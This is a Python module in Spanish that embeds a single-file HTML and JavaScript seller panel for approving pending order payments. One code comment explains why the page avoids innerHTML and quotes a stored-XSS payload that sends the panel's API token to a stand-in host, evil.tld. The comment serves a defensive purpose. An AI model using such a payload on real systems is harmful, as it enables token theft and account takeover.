"""Panel del vendedor: aprobar pagos con un clic.

Un solo HTML servido por la propia API (mismo origen que Cloud Run, así no hay
CORS ni hosting aparte). Muestra los pedidos con pago por revisar; el vendedor
le da "Aprobar" y la API factura y despacha, mandándole la factura al cliente.

Filosofía: menos es más. Sin frameworks, sin build, sin dependencias. Un archivo.
"""

from __future__ import annotations

# El token se pide una vez y se guarda en localStorage; va como cabecera
# x-api-key en cada llamada. Si la API no tiene API_TOKEN, funciona igual.
PANEL_HTML = """<!doctype html>
<html lang="es">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Pagos por aprobar</title>
<style>
  :root { color-scheme: light dark; }
  * { box-sizing: border-box; }
  body {
    font-family: system-ui, -apple-system, sans-serif;
    max-width: 640px; margin: 0 auto; padding: 20px;
    background: #f5f6f8; color: #1a1a1a;
  }
  @media (prefers-color-scheme: dark) {
    body { background: #16181c; color: #e8e8e8; }
    .card { background: #22252b !important; border-color: #333 !important; }
    input { background: #2a2d33; color: #e8e8e8; border-color: #444; }
  }
  h1 { font-size: 1.3rem; margin: 0 0 4px; }
  .sub { color: #888; font-size: .85rem; margin: 0 0 18px; }
  #token-row { display: flex; gap: 8px; margin-bottom: 16px; }
  input { flex: 1; padding: 9px 11px; border: 1px solid #ccc; border-radius: 8px; font-size: .9rem; }
  button {
    border: 0; border-radius: 8px; padding: 9px 16px; font-size: .9rem;
    font-weight: 600; cursor: pointer; background: #2563eb; color: #fff;
  }
  button:disabled { opacity: .5; cursor: default; }
  .card {
    background: #fff; border: 1px solid #e3e5e9; border-radius: 12px;
    padding: 16px; margin-bottom: 12px;
  }
  .card h2 { font-size: 1.05rem; margin: 0 0 2px; }
  .card .meta { color: #888; font-size: .82rem; margin: 0 0 10px; }
  .card .lineas { font-size: .9rem; margin: 0 0 12px; white-space: pre-line; }
  .card .total { font-weight: 700; }
  .estado {
    display: inline-block; font-size: .72rem; font-weight: 700;
    padding: 2px 8px; border-radius: 999px; margin-left: 6px; vertical-align: middle;
  }
  .estado.rev { background: #fde68a; color: #78350f; }
  .estado.pend { background: #cbd5e1; color: #1e293b; }
  .aprobar { background: #16a34a; width: 100%; margin-top: 4px; }
  .vacio { text-align: center; color: #999; padding: 40px 0; }
  .err { color: #dc2626; font-size: .85rem; min-height: 1.2em; }
</style>
</head>
<body>
  <h1>Pagos por aprobar</h1>
  <p class="sub">Se actualiza solo cada 5 s. Aprobar factura y despacha al instante.</p>

  <div id="token-row">
    <input id="token" type="password" placeholder="Token de la API (si tiene)">
    <button onclick="guardarToken()">Guardar</button>
  </div>
  <p class="err" id="err"></p>

  <div id="lista"><p class="vacio">Cargando…</p></div>

<script>
let TOKEN = localStorage.getItem("panel_token") || "";
document.getElementById("token").value = TOKEN;

function guardarToken() {
  TOKEN = document.getElementById("token").value.trim();
  localStorage.setItem("panel_token", TOKEN);
  cargar();
}

function cab() {
  return TOKEN ? { "x-api-key": TOKEN } : {};
}

async function cargar() {
  const err = document.getElementById("err");
  try {
    const r = await fetch("pagos/pendientes", { headers: cab() });
    if (r.status === 401) { err.textContent = "Token inválido."; return; }
    err.textContent = "";
    const datos = await r.json();
    pintar(datos.pedidos || []);
  } catch (e) {
    err.textContent = "No se pudo conectar con la API.";
  }
}

// Todo lo que se pinta acá viene de datos que ESCRIBE EL CLIENTE por chat:
// `p.cliente` es cliente.nombre, texto crudo de WhatsApp (ver flujo.py,
// gate_registro), y `p.detalle` sale de los nombres de producto. Con innerHTML
// eso era XSS almacenado: bastaba que alguien se "llamara"
//   <img src=x onerror="fetch('https://evil.tld/?t='+localStorage.panel_token)">
// para que el navegador del vendedor le entregara el API_TOKEN — el mismo que
// abre /pagos/aprobar, /admin/pedidos y /admin/fichas. Por eso todo el nodo se
// construye con createElement + textContent, y el botón con addEventListener:
// ni una sola interpolación de datos dentro de HTML.
function elem(tag, clase, texto) {
  const e = document.createElement(tag);
  if (clase) e.className = clase;
  if (texto !== undefined && texto !== null) e.textContent = String(texto);
  return e;
}

function pintar(pedidos) {
  const lista = document.getElementById("lista");
  lista.replaceChildren();
  if (!pedidos.length) {
    lista.appendChild(elem("p", "vacio", "No hay pagos por aprobar."));
    return;
  }
  for (const p of pedidos) {
    const clase = p.estado === "PAGO_EN_REVISION" ? "rev" : "pend";
    const etq = p.estado === "PAGO_EN_REVISION" ? "pago recibido" : "esperando pago";

    const card = elem("div", "card");
    const h2 = elem("h2", null, p.cliente);
    h2.appendChild(elem("span", "estado " + clase, etq));
    card.appendChild(h2);
    card.appendChild(elem("p", "meta", `${p.pedido_id} · ${p.telefono}`));
    card.appendChild(elem("p", "lineas", p.detalle));
    card.appendChild(elem("p", "total", `Total ${p.moneda}${p.total}`));

    const btn = elem("button", "aprobar", "✅ Aprobar y facturar");
    btn.addEventListener("click", () => aprobar(p.pedido_id, btn));
    card.appendChild(btn);

    lista.appendChild(card);
  }
}

async function aprobar(pedidoId, btn) {
  btn.disabled = true; btn.textContent = "Aprobando…";
  try {
    const r = await fetch("pagos/aprobar", {
      method: "POST",
      headers: { "Content-Type": "application/json", ...cab() },
      body: JSON.stringify({ pedido_id: pedidoId }),
    });
    const d = await r.json();
    if (!d.ok) { btn.disabled = false; btn.textContent = "Reintentar"; return; }
    cargar();
  } catch (e) {
    btn.disabled = false; btn.textContent = "Reintentar";
  }
}

cargar();
setInterval(cargar, 5000);
</script>
</body>
</html>
"""
